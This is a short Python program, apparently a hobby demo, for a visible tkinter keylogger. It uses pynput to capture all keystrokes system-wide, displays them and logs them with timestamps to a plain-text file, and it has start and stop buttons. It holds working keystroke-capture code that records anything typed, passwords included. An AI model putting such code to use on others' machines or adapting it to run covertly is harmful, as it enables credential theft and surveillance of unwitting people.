import tkinter as tk
import pynput.keyboard
import logging

class KeyLoggerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Keylogger GUI")
        self.root.geometry("400x400")
        self.root.config(bg="#f0f0f0")

        # Set up logging to save the keystrokes
        self.log_file = "keylog.txt"
        logging.basicConfig(filename=self.log_file, level=logging.INFO, format='%(asctime)s - %(message)s')

        # Define variables for listener and logging state
        self.listener = None
        self.is_logging = False

        # Label to display the key that was pressed
        self.key_label = tk.Label(self.root, font=('Arial', 24, 'bold'), width=20, height=4, bg="#f0f0f0", fg="#333333", relief="solid", bd=2)
        self.key_label.pack(pady=20)

        # Button to start/stop the keylogger
        self.start_stop_button = tk.Button(self.root, text="Start Keylogger", font=('Arial', 14, 'bold'), width=20, height=2, bg="#4CAF50", fg="white", relief="raised", bd=4, command=self.start_keylogger)
        self.start_stop_button.pack(pady=10)

        # Button to stop the keylogger
        self.stop_button = tk.Button(self.root, text="Stop Keylogger", font=('Arial', 14, 'bold'), width=20, height=2, bg="#FF6347", fg="white", relief="raised", bd=4, command=self.stop_keylogger)
        self.stop_button.pack(pady=10)

        # Label to show the current status of the keylogger
        self.status_label = tk.Label(self.root, font=('Arial', 16, 'italic'), width=20, height=2, bg="#f0f0f0", fg="#FF6347")
        self.status_label.pack(pady=20)

    # Function to handle key press
    def on_press(self, key):
        try:
            if key.char is None:  # Special key (e.g., shift, ctrl)
                logging.info(f"Special key {key.name} pressed")
                self.display_key(f"Special key {key.name}")
            else:
                logging.info(f"Key {key.char} pressed")  # Log the key press
                self.display_key(key.char)
        except AttributeError:
            logging.info(f"Special key {key} pressed")
            self.display_key(f"Special key {key}")

    # Function to update the GUI with the pressed key
    def display_key(self, key):
        self.key_label.config(text=key)

    # Function to start the keylogger
    def start_keylogger(self):
        if not self.is_logging:
            self.listener = pynput.keyboard.Listener(on_press=self.on_press)
            self.listener.start()  # Start the listener thread
            self.start_stop_button.config(text="Stop Keylogger", bg="#FF6347", fg="white")
            self.status_label.config(text="Keylogger Running", fg="#32CD32")
            self.is_logging = True

    # Function to stop the keylogger
    def stop_keylogger(self):
        if self.is_logging:
            self.listener.stop()  # Stop the listener thread
            self.start_stop_button.config(text="Start Keylogger", bg="#4CAF50", fg="white")
            self.status_label.config(text="Keylogger Stopped", fg="#FF6347")
            self.is_logging = False

# Main function to run the application
if __name__ == "__main__":
    root = tk.Tk()
    app = KeyLoggerApp(root)
    root.mainloop()